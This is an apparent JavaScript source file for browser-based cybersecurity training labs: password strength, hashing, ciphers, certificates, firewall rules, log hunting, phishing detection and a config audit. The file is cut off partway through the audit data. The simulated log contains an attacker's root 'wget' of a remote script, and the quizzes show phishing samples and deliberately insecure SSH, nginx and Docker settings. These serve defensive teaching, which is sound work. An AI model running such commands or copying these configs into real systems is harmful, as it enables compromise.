(function(){
"use strict";
var L=window.LABS=window.LABS||{},U=window.U;
function esc(s){return String(s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;");}
function rnd(a,b){return a+Math.floor(Math.random()*(b-a+1));}

/* ---------- SHA-256 (sync, UTF-8) ---------- */
var K=[0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
function sha256(str){var b=Array.from(new TextEncoder().encode(str)),l=b.length*8;b.push(0x80);while(b.length%64!==56)b.push(0);for(var i=7;i>=0;i--)b.push(Math.floor(l/Math.pow(2,i*8))&255);
 var H=[0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19],w=new Array(64);
 function r(x,n){return (x>>>n)|(x<<(32-n));}
 for(var o=0;o<b.length;o+=64){for(var t=0;t<16;t++)w[t]=(b[o+t*4]<<24)|(b[o+t*4+1]<<16)|(b[o+t*4+2]<<8)|b[o+t*4+3];
  for(t=16;t<64;t++){var s0=r(w[t-15],7)^r(w[t-15],18)^(w[t-15]>>>3),s1=r(w[t-2],17)^r(w[t-2],19)^(w[t-2]>>>10);w[t]=(w[t-16]+s0+w[t-7]+s1)|0;}
  var a=H[0],c=H[1],d=H[2],e=H[3],f=H[4],g=H[5],h=H[6],k=H[7];
  for(t=0;t<64;t++){var S1=r(f,6)^r(f,11)^r(f,25),ch=(f&g)^(~f&h),T1=(k+S1+ch+K[t]+w[t])|0,S0=r(a,2)^r(a,13)^r(a,22),mj=(a&c)^(a&d)^(c&d),T2=(S0+mj)|0;k=h;h=g;g=f;f=(e+T1)|0;e=d;d=c;c=a;a=(T1+T2)|0;}
  H[0]=(H[0]+a)|0;H[1]=(H[1]+c)|0;H[2]=(H[2]+d)|0;H[3]=(H[3]+e)|0;H[4]=(H[4]+f)|0;H[5]=(H[5]+g)|0;H[6]=(H[6]+h)|0;H[7]=(H[7]+k)|0;}
 return H.map(function(x){return ("00000000"+(x>>>0).toString(16)).slice(-8);}).join("");}
U.sha256=sha256;

/* ================= CIA / risk ================= */
var RISK=[["An employee left their computer unlocked and a colleague read everyone's salaries","c",2,2],["Ransomware encrypted the server's files","a",3,3],["Someone secretly changed invoice prices in the database","i",2,3],["A power cut stopped the server for two hours with no UPS","a",3,2],["Customer passwords leaked on the internet","c",2,3],["A forged message in the manager's name changed the payment account","i",2,3],["A DDoS flooding attack took down the company website","a",2,2],["A security camera with the default password streams to the public","c",3,2]];
L.cia=function(el){U.lab(el,"Classify the incident: which pillar did it hit?");var i=0,right=0;var q=U.el("div","box idea",null,el);
 var seg=U.seg(el,[["c","🔒 Confidentiality"],["i","✍ Integrity"],["a","⚡ Availability"]],"",function(v){test(v);},"pick");var fb=U.el("div","note",null,el),mat=U.el("div","riskmat",null,el),placed=[];
 function load(){q.innerHTML="<p><b>"+(i+1)+"/"+RISK.length+"</b> — "+RISK[i][0]+"</p>";seg.set("");}
 function test(v){var r=RISK[i];if(v===r[1]){right++;placed.push(r);fb.textContent="✓ Correct.";fb.style.color="var(--ok)";draw();U.emit("cia",{right:right});setTimeout(function(){i++;if(i<RISK.length)load();else{q.innerHTML="<p>🎉 Cases done:"+right+" correct. Note in the matrix: red comes first.</p>";}},900);}
  else{fb.textContent={c:"Confidentiality: did someone see it who shouldn't?",i:"Integrity: did the data change without permission?",a:"Availability: did the service stop for its users?"}[r[1]]+" ← think again.";fb.style.color="var(--warn)";}}
 function draw(){var h='<div class="rm"><span class="ax">Impact →</span>';for(var y=3;y>=1;y--){for(var x=1;x<=3;x++){var s=x*y,c=s>=6?"#E24B4A":s>=3?"#EF9F27":"#639922",items=placed.filter(function(p){return p[2]===x&&p[3]===y;});h+='<div class="rc" style="background:'+c+'33;border-color:'+c+'">'+items.map(function(p){return '<span title="'+p[0]+'">'+{c:"🔒",i:"✍",a:"⚡"}[p[1]]+'</span>';}).join("")+'</div>';}}
  mat.innerHTML=h+'<span class="ax2">Likelihood →</span></div>';}
 load();draw();U.emit("cia",{right:0});};

/* ================= password strength ================= */
var COMMON=["123456","password","123456789","12345678","qwerty","111111","abc123","admin","admin123","letmein","welcome","iloveyou","000000","1q2w3e4r","password1","qwerty123","dragon","football","monkey","sunshine","syria","latakia","p@ssw0rd","123123","aa123456"];
L.pwd=function(el){U.lab(el,"Password strength: how many years does an attacker need?");
 var inp=document.createElement("input");inp.className="dbin";inp.dir="ltr";inp.style.width="100%";inp.placeholder="Type a test password (don't type your real password)";el.appendChild(inp);
 var meter=U.el("div","pmeter","<i></i>",el),cards=U.cards(el,[["e","Entropy"],["on","Online attack (100/s)"],["off","Attack on a stolen hash (10 billion/s)"]]),why=U.el("ul",null,null,el);
 var row=U.el("div","seg",null,el),gen=U.el("button","btn primary","🎲 Generate a passphrase",row);gen.type="button";
 var WORDS=["sun","mountain","coffee","sea","book","window","olive","train","cloud","key","lemon","ship","garden","star","valley","pen","mill","lantern","orange","rock"],st={tried:0};
 function fmtT(s){if(s<1)return "Under a second";var u=[[31536000*1e6,"A million years"],[31536000*1000,"A thousand years"],[31536000,"A year"],[86400,"day"],[3600,"hour"],[60,"minute"],[1,"A second"]];for(var i=0;i<u.length;i++)if(s>=u[i][0]){var v=s/u[i][0];return (v>=1e6?"More than a million":Math.round(v).toLocaleString("en"))+" "+u[i][1];}return "";}
 function calc(){var p=inp.value,notes=[],pool=0;if(/[a-z]/.test(p))pool+=26;if(/[A-Z]/.test(p))pool+=26;if(/[0-9]/.test(p))pool+=10;if(/[^A-Za-z0-9؀-ۿ ]/.test(p))pool+=33;if(/[؀-ۿ]/.test(p))pool+=36;if(/ /.test(p))pool+=1;
  var len=Array.from(p).length,e=len*Math.log2(Math.max(pool,1)),low=p.toLowerCase();
  if(COMMON.indexOf(low)>=0||COMMON.indexOf(low.replace(/[0-9!]+$/,""))>=0){e=Math.min(e,8);notes.push("❌ Among the most common leaked passwords: cracked in the first attempts.");}
  if(/(.)\1\1/.test(p)){e-=8;notes.push("⚠ The same character repeated.");}
  if(/(19|20)\d\d/.test(p)){e-=10;notes.push("⚠ It contains a year: attackers try dates first.");}
  if(/(qwer|asdf|zxcv|1234|abcd)/i.test(p)){e-=10;notes.push("⚠ A keyboard sequence.");}
  if(/^[A-Z][a-z]+[0-9]+[!@#]?$/.test(p)){e-=10;notes.push("⚠ The classic pattern: a capitalized word + digits + a symbol. Dictionaries contain it.");}
  e=Math.max(0,e);if(len&&len<12)notes.push("💡 Length matters more than complexity: make it 14 characters or more.");if(len>=16&&e>=70)notes.push("✓ Excellent. Store it in a password manager, and don't reuse it on two sites.");
  var g=Math.pow(2,e)/2;cards.set("e",Math.round(e)+" bits",e<40?"var(--bad)":e<65?"var(--warn)":"var(--ok)");cards.set("on",fmtT(g/100));cards.set("off",fmtT(g/1e10),e<50?"var(--bad)":"");
  var pct=Math.min(100,e/90*100);meter.firstChild.style.width=pct+"%";meter.firstChild.style.background=e<40?"var(--bad)":e<65?"var(--warn)":"var(--ok)";why.innerHTML=notes.map(function(n){return "<li>"+n+"</li>";}).join("");
  st.tried++;if(e>=75)st.strong=1;if(COMMON.indexOf(low)>=0)st.weak=1;U.emit("pwd",st);}
 inp.oninput=calc;gen.onclick=function(){var a=new Uint32Array(5);(window.crypto||window.msCrypto).getRandomValues(a);inp.value=Array.from(a).map(function(x){return WORDS[x%WORDS.length];}).join("-")+"-"+(a[0]%90+10);st.gen=1;calc();};
 inp.value="Latakia2024!";calc();st.tried=0;U.emit("pwd",{tried:0});};

/* ================= hashing / salt ================= */
L.hash=function(el){U.lab(el,"Hashing and salt: why aren't passwords stored as they are?");
 var inp=document.createElement("input");inp.className="dbin";inp.dir="ltr";inp.style.width="100%";inp.value="password";el.appendChild(inp);
 var salt=U.checks(el,[{id:"salt",label:"Add a random salt before hashing",value:false}],upd);var sv="";
 var out=U.el("div","code",null,el),diff=U.el("div","note",null,el),rt=U.el("div","box",null,el);var prev=null,st={};
 var TABLE={};COMMON.forEach(function(w){TABLE[sha256(w)]=w;});
 function bits(a,b){var n=0;for(var i=0;i<a.length;i++){var x=parseInt(a[i],16)^parseInt(b[i],16);while(x){n+=x&1;x>>=1;}}return n;}
 function upd(){var useS=salt.v("salt");if(useS&&!sv){var a=new Uint8Array(8);crypto.getRandomValues(a);sv=Array.from(a).map(function(x){return ("0"+x.toString(16)).slice(-2);}).join("");}if(!useS)sv="";
  var h=sha256(sv+inp.value);out.textContent=(useS?"salt = "+sv+"\n":"")+"SHA-256("+(useS?"salt + ":"")+JSON.stringify(inp.value)+") =\n"+h;
  if(prev&&prev!==h){var b=bits(prev,h);diff.innerHTML="🌪 The avalanche effect: <b>"+b+"</b> of 256 bits changed (≈"+Math.round(b/2.56)+"%) from a small change in the input.";if(b>90)st.aval=1;}
  prev=h;var hit=TABLE[h];rt.innerHTML=hit?"<h4>🔓 The attacker found it in a \"rainbow table\"</h4><p>This hash is precomputed for the password <b dir=\"ltr\">"+esc(hit)+"</b>. If your database were stolen, it would be exposed instantly.</p>":"<h4>🔒 Not in the table</h4><p>"+(useS?"The salt made the hash unique, so precomputed tables are useless, even if the password is common.":"It isn't among the precomputed common passwords.")+"</p>";
  rt.className="box "+(hit?"warn":"learn");if(hit)st.found=1;if(useS&&COMMON.indexOf(inp.value)>=0)st.saved=1;U.emit("hash",st);}
 inp.oninput=upd;upd();U.el("p","cap","Real systems use deliberately slow algorithms like bcrypt or Argon2, not SHA-256 alone, because slowness kills guessing attempts.",el);};
var COMMON2=COMMON;

/* ================= crypto playground ================= */
L.cryptoplay=function(el){U.lab(el,"Encryption playground");var tab=U.seg(el,[["caesar","Caesar and breaking it"],["dh","Key exchange (colors)"],["rsa","RSA public key"]],"caesar",draw,"tab");var box=U.el("div",null,null,el),st={};
 var AR="ABCDEFGHIJKLMNOPQRSTUVWXYZ";
 function caesar(s,k){return Array.from(s).map(function(c){var i=AR.indexOf(c);return i<0?c:AR[(i+k+AR.length*10)%AR.length];}).join("");}
 function draw(t){t=t||tab.value;box.innerHTML="";st[t]=1;U.emit("cryptoplay",st);
  if(t==="caesar"){var msg="MEET TOMORROW IN THE WAREHOUSE",k=rnd(3,20),ct=caesar(msg,k);U.el("p",null,"A message we intercepted, encrypted by shifting the letters. Move the slider until it becomes readable:",box);U.el("div","code",ct,box).dir="rtl";
   var c=U.controls(box,[{id:"k",label:"Shift",min:0,max:27,value:0}],function(){o.textContent=caesar(ct,-c.v("k"));if(c.v("k")===k){f.innerHTML="✓ You broke it by trying only 26 possibilities! That's why real encryption needs a key of hundreds of bits: AES-256 has 2<sup>256</sup> possibilities.";f.style.color="var(--ok)";st.cracked=1;U.emit("cryptoplay",st);}});var o=U.el("div","code",ct,box),f=U.el("div","note",null,box);o.dir="rtl";}
  if(t==="dh"){U.el("p",null,"How do two parties agree on a shared secret when the eavesdropper sees everything? With mixing that can't be undone:",box);
   var a=U.controls(box,[{id:"a",label:"Ahmad's secret color",min:0,max:360,value:20},{id:"b",label:"Bushra's secret color",min:0,max:360,value:200}],dd);var sv=U.svg(box,640,180);
   function mix(h1,h2){return "hsl("+((h1+h2)/2%360)+",65%,55%)";}
   function dd(){var A=a.v("a"),B=a.v("b"),P=120,sw=function(x,y,c,t){return '<rect x="'+(x-34)+'" y="'+(y-22)+'" width="68" height="44" rx="10" fill="'+c+'"/>'+U.txt(x,y+40,t,{anchor:"middle",size:11});};
    var pa="hsl("+((P+A)/2)+",65%,55%)",pb="hsl("+((P+B)/2)+",65%,55%)",s1="hsl("+(((P+B)/2+A)/2)+",65%,55%)";
    sv.innerHTML=sw(60,40,"hsl("+P+",65%,55%)","Public color")+sw(200,40,"hsl("+A+",65%,55%)","Ahmad's secret")+sw(440,40,"hsl("+B+",65%,55%)","Bushra's secret")+sw(200,120,pa,"Ahmad sends")+sw(440,120,pb,"Bushra sends")+sw(320,40,"#444","The eavesdropper sees only the public and sent colors")+sw(580,120,s1,"Shared secret ✓");}dd();
   U.el("p","cap","Each mixes the other's sent color with their own secret, so both reach the same final color. The eavesdropper can't \"separate\" the colors. In reality the mixing is a mathematical operation (modular exponentiation) that is hard to reverse.",box);}
  if(t==="rsa"){var P=[[61,53],[17,11],[47,59]][rnd(0,2)],p=P[0],q=P[1],n=p*q,ph=(p-1)*(q-1),e=17;while(gcd(e,ph)!==1)e+=2;var d=inv(e,ph);
   box.innerHTML='<p>The public key <code dir="ltr">(n='+n+', e='+e+')</code> is published to everyone. The private key <code dir="ltr">d='+d+'</code> is known only to its owner.</p>';
   var m=U.controls(box,[{id:"m",label:"Message (a number)",min:2,max:Math.min(n-1,200),value:42}],function(){go();});var o=U.el("div","code",null,box);o.dir="ltr";
   function go(){var M=m.v("m"),C=pw(M,e,n),D=pw(C,d,n);o.textContent="Encrypt with the public key:  c = m^e mod n ="+M+"^"+e+" mod "+n+" = "+C+"\nDecrypt with the private key: m = c^d mod n ="+C+"^"+d+" mod "+n+" = "+D+(D===M?"  ✓":"");st.rsa=1;U.emit("cryptoplay",st);}go();
   U.el("p","cap","To break it you must factor n into its two factors. With"+n+" it's easy, but with a 617-digit number (RSA-2048) it takes thousands of years.",box);}}
 function gcd(a,b){return b?gcd(b,a%b):a;}function inv(a,m){var t=0,nt=1,r=m,nr=a;while(nr){var qq=Math.floor(r/nr),x=t-qq*nt;t=nt;nt=x;x=r-qq*nr;r=nr;nr=x;}return (t+m)%m;}
 function pw(b,e,m){var r=1;b%=m;while(e>0){if(e&1)r=r*b%m;b=b*b%m;e>>=1;}return r;}
 draw();};

/* ================= certificate inspector ================= */
var CERTS=[{url:"https://bank-sy.com",cn:"bank-sy.com",iss:"DigiCert TLS RSA",to:"2027-08-01",chain:true,ans:"ok"},{url:"https://mail.company.sy",cn:"mail.company.sy",iss:"Let's Encrypt R11",to:"2026-11-02",chain:true,ans:"exp"},{url:"https://paypa1-secure.com",cn:"paypa1-secure.com",iss:"Let's Encrypt R10",to:"2027-01-20",chain:true,ans:"phish"},{url:"https://intranet.local",cn:"intranet.local",iss:"intranet.local",to:"2030-01-01",chain:false,self:true,ans:"self"},{url:"https://shop.example.com",cn:"www.other-site.com",iss:"Sectigo RSA",to:"2027-03-03",chain:true,ans:"name"},{url:"https://portal.ministry.sy",cn:"portal.ministry.sy",iss:"Unknown Intermediate CA",to:"2027-05-05",chain:false,ans:"chain"}];
var VERD=[["ok","✓ Valid"],["exp","Expired"],["name","The name doesn't match"],["self","Self-signed"],["chain","Incomplete chain"],["phish","Technically valid, but the site is fake"]];
L.cert=function(el){U.lab(el,"Inspect the certificate: do you trust this site?");var i=0,right=0,card=U.el("div","certcard",null,el);var seg=U.seg(el,VERD,"",function(v){test(v);},"v");var fb=U.el("div","note",null,el);
 var EXP={ok:"Everything matches: the name, the date, and the signing authority is known.",exp:"The expiry date has passed (today is 2026-12-10). The browser will warn. The fix: renew the certificate (certbot renew).",name:"The certificate was issued for another site. Either a configuration mistake or an intercepted connection.",self:"The signer is the site itself. Acceptable internally only if you distribute your certificate to employees' devices; otherwise it carries no trust.",chain:"The intermediate authority is unknown to the browser: the server didn't send the intermediate certificate (fullchain).",phish:"The padlock doesn't mean the site is honest! paypa1 with the digit 1 instead of the letter l. The certificate only proves you're talking to the owner of that name."};
 function load(){var c=CERTS[i];card.innerHTML='<div class="addr" dir="ltr">🔒 '+c.url+'</div><table class="t" dir="ltr"><tr><th>Issued to (CN)</th><td>'+c.cn+'</td></tr><tr><th>Issued by</th><td>'+c.iss+'</td></tr><tr><th>Valid until</th><td>'+c.to+'</td></tr><tr><th>Chain</th><td>'+(c.self?"Self-signed":c.chain?"Root CA ✓ trusted":"Intermediate ✗ not found")+'</td></tr></table><p class="cap">'+(i+1)+' / '+CERTS.length+'</p>';seg.set("");fb.textContent="";}
 function test(v){var c=CERTS[i];if(v===c.ans){right++;fb.textContent="✓ "+EXP[c.ans];fb.style.color="var(--ok)";U.emit("cert",{right:right});setTimeout(function(){i=(i+1)%CERTS.length;load();},2600);}else{fb.textContent="✗ Check the fields carefully: the name against the address, the date, the signing authority.";fb.style.color="var(--warn)";}}
 load();U.emit("cert",{right:0});};

/* ================= firewall rule builder ================= */
var PKTS=[["A visitor from the internet opens the website","203.0.113.7",443,"tcp","allow"],["A visitor opens the website over HTTP","198.51.100.9",80,"tcp","allow"],["The network admin connects via SSH from the office","192.168.1.25",22,"tcp","allow"],["A stranger from the internet tries SSH","45.33.12.8",22,"tcp","deny"],["An attempt to reach the database from the internet","91.200.1.4",3306,"tcp","deny"],["The camera software from inside on 3306","192.168.1.40",3306,"tcp","allow"],["A port scan on 23 (Telnet)","185.10.10.10",23,"tcp","deny"],["A DNS request from inside","192.168.1.30",53,"udp","deny"]];
function inNet(ip,cidr){if(cidr==="any")return true;var p=cidr.split("/"),b=+(p[1]||32),a=ip.split(".").map(Number),c=p[0].split(".").map(Number);if(c.length!==4)return false;var A=((a[0]<<24)|(a[1]<<16)|(a[2]<<8)|a[3])>>>0,C=((c[0]<<24)|(c[1]<<16)|(c[2]<<8)|c[3])>>>0,m=b?(~0<<(32-b))>>>0:0;return (A&m)===(C&m);}
L.fw=function(el){U.lab(el,"Build the server's firewall: rules are read from the top, and the first match wins");
 U.el("p","cap","The server offers a website (80 and 443), SSH for administration from the office network 192.168.1.0/24 only, and a MySQL database (3306) for internal devices only. Everything else is blocked.",el);
 var rules=[["allow","tcp","any","443"]],pol=U.seg(el,[["accept","Default policy: allow"],["drop","Default policy: deny"]],"accept",eval_,"pol");
 var tb=U.el("div",null,null,el),add=U.el("div","fwadd",null,el);
 function sel(opts){var s=document.createElement("select");s.className="dbin";s.style.minWidth="80px";opts.forEach(function(o){var x=document.createElement("option");x.value=o[0];x.textContent=o[1];s.appendChild(x);});add.appendChild(s);return s;}
 var sa=sel([["allow","Allow"],["deny","Deny"]]),sp=sel([["tcp","TCP"],["udp","UDP"]]),ss=document.createElement("input");ss.className="dbin";ss.dir="ltr";ss.value="any";ss.style.minWidth="140px";add.appendChild(ss);var sd=document.createElement("input");sd.className="dbin";sd.dir="ltr";sd.value="80";sd.style.minWidth="70px";add.appendChild(sd);var ab=U.el("button","btn primary","➕ Add a rule",add);ab.type="button";
 ab.onclick=function(){if(ss.value!=="any"&&!/^\d+\.\d+\.\d+\.\d+(\/\d+)?$/.test(ss.value.trim()))return;rules.push([sa.value,sp.value,ss.value.trim(),sd.value.trim()]);draw();};
 var res=U.el("div",null,null,el),cmd=U.el("div","code",null,el),st={};
 function draw(){tb.innerHTML='<table class="t" dir="ltr"><tr><th>#</th><th>action</th><th>proto</th><th>from</th><th>port</th><th></th></tr>'+rules.map(function(r,i){return '<tr><td>'+(i+1)+'</td><td style="color:'+(r[0]==="allow"?"var(--ok)":"var(--bad)")+'">'+r[0]+'</td><td>'+r[1]+'</td><td>'+r[2]+'</td><td>'+r[3]+'</td><td><button type="button" data-u="'+i+'">↑</button><button type="button" data-d="'+i+'">✕</button></td></tr>';}).join("")+'</table>';
  tb.querySelectorAll("[data-u]").forEach(function(b){b.onclick=function(){var i=+b.dataset.u;if(i>0){var t=rules[i];rules[i]=rules[i-1];rules[i-1]=t;draw();}};});tb.querySelectorAll("[data-d]").forEach(function(b){b.onclick=function(){rules.splice(+b.dataset.d,1);draw();};});eval_();}
 function eval_(){var ok=0;var h='<table class="t"><tr><th>Traffic</th><th>Expected</th><th>Result</th><th>Rule</th></tr>';
  PKTS.forEach(function(p){var hit=-1,act=pol.value==="accept"?"allow":"deny";for(var i=0;i<rules.length;i++){var r=rules[i];if(r[1]===p[3]&&inNet(p[1],r[2])&&(r[3]==="any"||+r[3]===p[2])){hit=i;act=r[0];break;}}
   var good=act===p[4];if(good)ok++;h+='<tr class="'+(good?"jm":"jl")+'"><td>'+p[0]+' <small dir="ltr">'+p[1]+':'+p[2]+'/'+p[3]+'</small></td><td>'+(p[4]==="allow"?"✓ Passes":"⛔ Blocked")+'</td><td>'+(act==="allow"?"✓ Passed":"⛔ Blocked")+'</td><td>'+(hit>=0?"#"+(hit+1):"Default")+'</td></tr>';});
  res.innerHTML=h+'</table><p class="note" style="color:'+(ok===PKTS.length?"var(--ok)":"var(--warn)")+'">'+ok+' / '+PKTS.length+' correct'+(ok===PKTS.length?" 🎉 A tight firewall!":"")+'</p>';
  cmd.textContent="# The ufw equivalent on Linux:\nsudo ufw default"+(pol.value==="accept"?"allow":"deny")+" incoming\n"+rules.map(function(r){return "sudo ufw "+r[0]+" "+(r[2]==="any"?"":"from "+r[2]+" to any ")+"port "+r[3]+" proto "+r[1];}).join("\n")+"\nsudo ufw enable";
  st.ok=ok;st.all=ok===PKTS.length;st.drop=pol.value==="drop";U.emit("fw",st);}
 draw();};

/* ================= log hunt ================= */
function genLog(){var L=[],t=new Date(2026,11,9,1,58,0),ips=["91.240.118.172","45.95.147.231","185.224.128.84"],users=["root","admin","test","ubuntu","oracle","pi","user","support"];
 function ts(){t=new Date(t.getTime()+rnd(1,25)*1000);var m=["Dec"][0];return m+" "+String(t.getDate()).padStart(2," ")+" "+[t.getHours(),t.getMinutes(),t.getSeconds()].map(function(x){return String(x).padStart(2,"0");}).join(":");}
 var ans={fails:0,ip:ips[0],user:"support",first:""},cnt={};
 for(var i=0;i<26;i++){var ip=i<4?ips[1]:i<6?ips[2]:ips[0],u=users[rnd(0,users.length-1)];if(i%5===0)L.push(ts()+" srv-01 sshd[2"+rnd(100,999)+"]: Accepted publickey for samer from 192.168.1.25 port "+rnd(40000,60000)+" ssh2");
  L.push(ts()+" srv-01 sshd[3"+rnd(100,999)+"]: Failed password for "+(Math.random()<0.4?"invalid user ":"")+u+" from "+ip+" port "+rnd(30000,65000)+" ssh2");ans.fails++;cnt[ip]=(cnt[ip]||0)+1;
  if(i%7===3)L.push(ts()+" srv-01 CRON[4"+rnd(100,999)+"]: pam_unix(cron:session): session opened for user root");}
 for(var j=0;j<4;j++){L.push(ts()+" srv-01 sshd[3"+rnd(100,999)+"]: Failed password for support from "+ips[0]+" port "+rnd(30000,65000)+" ssh2");ans.fails++;cnt[ips[0]]++;}
 var tt=ts();ans.first=tt.split(" ").pop();L.push(tt+" srv-01 sshd[3999]: Accepted password for support from "+ips[0]+" port 51515 ssh2");L.push(ts()+" srv-01 sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/bin/wget http://"+ips[0]+"/x.sh");
 ans.ipn=cnt[ips[0]];return {lines:L,ans:ans};}
L.loghunt=function(el){U.lab(el,"Log hunting: what happened on the server last night?");var g=genLog();
 var f=document.createElement("input");f.className="dbin";f.dir="ltr";f.placeholder="Filter: type text such as Failed, Accepted or an IP address";f.style.width="100%";el.appendChild(f);
 var info=U.el("p","cap",null,el),box=U.el("div","code logbox",null,el);
 function show(){var v=f.value.trim(),re=null;try{re=v?new RegExp(v,"i"):null;}catch(e){}var ls=g.lines.filter(function(l){return !re||re.test(l);});info.textContent=ls.length+" lines of"+g.lines.length;box.innerHTML=ls.map(function(l){var c=/Failed/.test(l)?"lf":/Accepted password/.test(l)?"la":/sudo/.test(l)?"ls":"";return '<div class="'+c+'">'+esc(l)+'</div>';}).join("");U.emit("loghunt",{filtered:!!v});}
 f.oninput=show;show();
 var Q=[["How many failed login attempts (Failed password) in total?",String(g.ans.fails)],["Which IP address has the most failed attempts?",g.ans.ip],["Which account did the attacker log into with a password?",g.ans.user],["At what time (hh:mm:ss) did the break-in succeed?",g.ans.first]],ok={},cntOk=0;
 var qs=U.el("div","sqltasks",'<h4>Investigation questions</h4>',el);
 Q.forEach(function(q,i){var r=U.el("div","sqltask",'<i>'+(i+1)+'</i><span>'+q[0]+'</span>',qs);var inp=document.createElement("input");inp.className="dbin";inp.dir="ltr";inp.style.minWidth="140px";r.appendChild(inp);inp.onchange=inp.onkeyup=function(){if(!ok[i]&&inp.value.trim()===q[1]){ok[i]=1;cntOk++;r.classList.add("ok");r.querySelector("i").textContent="✓";U.emit("loghunt",{answered:cntOk});}};});
 U.el("div","box warn",'<h4>Now what?</h4><p>A successful login after dozens of failures from the same address, then a script downloaded with root privileges: the server is compromised. Disconnect it from the network, preserve the logs, and start the incident response plan. And prevention: SSH keys instead of passwords, plus fail2ban.</p>',el);
 U.emit("loghunt",{answered:0});};

/* ================= phishing ================= */
var MAILS=[{from:"Technical Support <support@micr0soft-help.com>",subj:"⚠ Your account will be closed within 24 hours",body:'<p>Dear user,</p><p>We have detected unusual activity. <span data-f="urg">You must verify immediately or your mailbox will be permanently suspended.</span></p><p><span data-f="link" class="fakelink" title="http://micr0soft-help.com.verify-login.ru/auth">Click here to verify your account</span></p><p><span data-f="gen">The Support Team</span></p>',flags:{from:"The domain micr0soft has a zero instead of an o, and it isn't the company's domain.",urg:"Time pressure and threats: the most common trick to stop you thinking.",link:"The real link (hover over it) ends in .ru: it has nothing to do with the company.",gen:"A generic signature and greeting without your name."},phish:true},
 {from:"Accounts <accounts@company.sy>",subj:"November invoice",body:'<p>Hi Fadi,</p><p>Attached is the maintenance invoice as agreed in Sunday\'s meeting.</p><p><span data-f="att" class="att">📎 invoice_nov.pdf.exe</span></p><p><span data-f="req">Please transfer the amount today to the new account, because our old account is frozen.</span></p><p>Nour — Accounts</p>',flags:{att:"A double extension: it looks like a PDF but it's an exe program!",req:"A payment-account change by email: classic fraud. Always verify by phone.",from:"The sender looks internal, but the reply-to address may differ. Check the headers."},need:["att","req"],phish:true},
 {from:"Samer — IT <samer@company.sy>",subj:"Scheduled server maintenance on Friday",body:'<p>Hi everyone,</p><p>Server SRV-01 will be down on Friday from 8 to 10 am for updates. No action is needed from you.</p><p>For questions, call me on extension 214.</p><p>Samer</p>',flags:{},phish:false}];
L.phish=function(el){U.lab(el,"Email investigator: click every suspicious sign, then judge");var i=0,found={},score=0;
 var mail=U.el("div","mailcard",null,el),row=U.el("div","seg",null,el),bp=U.el("button","btn","🎣 Phishing",row),bs=U.el("button","btn","✓ Valid",row);bp.type=bs.type="button";var fb=U.el("div","note",null,el),fl=U.el("ul",null,null,el);
 function load(){var m=MAILS[i];found={};fl.innerHTML="";fb.textContent="";mail.innerHTML='<div class="mh"><span data-f="from">From:'+esc(m.from)+'</span><b>'+m.subj+'</b></div><div class="mb">'+m.body+'</div><p class="cap">'+(i+1)+'/'+MAILS.length+' · hover the mouse over links to see where they go</p>';
  mail.querySelectorAll("[data-f]").forEach(function(s){s.style.cursor="pointer";s.onclick=function(){var k=s.dataset.f,t=m.flags[k];if(!t){fb.textContent="Nothing suspicious here.";return;}if(!found[k]){found[k]=1;s.classList.add("flagged");U.el("li",null,"🚩 "+t,fl);}};});}
 function judge(p){var m=MAILS[i],n=Object.keys(found).length,need=(m.need||Object.keys(m.flags)).length;
  if(p!==m.phish){fb.textContent="✗ "+(m.phish?"This is a phishing message. Look for the signs.":"This is a legitimate message: a known internal sender, with no links, requests or urgency.");fb.style.color="var(--bad)";return;}
  if(m.phish&&n<need){fb.textContent="Right verdict, but you found only"+n+" signs out of"+need+". Click everything that looks suspicious.";fb.style.color="var(--warn)";return;}
  score++;fb.textContent="✓ Excellent!";fb.style.color="var(--ok)";U.emit("phish",{score:score});setTimeout(function(){i++;if(i<MAILS.length)load();else{mail.innerHTML="<p>🎉 You've finished all three messages. The golden rule: don't click and don't transfer; verify through another channel.</p>";}},1500);}
 bp.onclick=function(){judge(true);};bs.onclick=function(){judge(false);};load();U.emit("phish",{score:0});};

/* ================= config audit ================= */
var AUD={
 ssh:{lb:"sshd_config",t:"/etc/ssh/sshd_config",lines:["Port 22","PermitRootLogin yes","PasswordAuthentication yes","PubkeyAuthentication yes","PermitEmptyPasswords yes","X11Forwarding no","MaxAuthTries 3","AllowUsers samer reem"],bad:{1:"Direct root login: set it to no, and log in with your account and then sudo.",2:"Passwords get guessed: rely on keys and set it to no.",4:"An account with no password can log in! Always no."}},
 nginx:{lb:"nginx",t:"/etc/nginx/sites-enabled/site",lines:["server {","  listen 80;","  server_name company.sy;","  root /var/www/html;","  autoindex on;","  location /backup/ { allow all; }","  server_tokens on;","  location ~ /\\.git { deny all; }","}"],bad:{1:"No HTTPS: add listen 443 ssl and redirect 80 to it.",4:"It shows a list of all files to any visitor.",5:"The backups folder is exposed to the world!",6:"It reveals the nginx version number to attackers: off."}},
 compose:{lb:"docker-compose",t:"docker-compose.yml",lines:["services:","  db:","    image: mysql:latest","    environment:","      MYSQL_ROOT_PASSWORD: 123456","    ports:","      - \"0.0.0.0:3306:3306\"","  app:","    image: company/app:1.4.2","    privileged: true","    restart: unless-stopped"],bad:{2:"latest: the version changes suddenly and breaks the system. Pin a number.",4:"A weak password written in plain text: use a .env file or secrets.",6:"The database is open on every network: bind it to 127.0.0.1 or don't publish the port.",9:"privileged gives the container full host privileges."}},
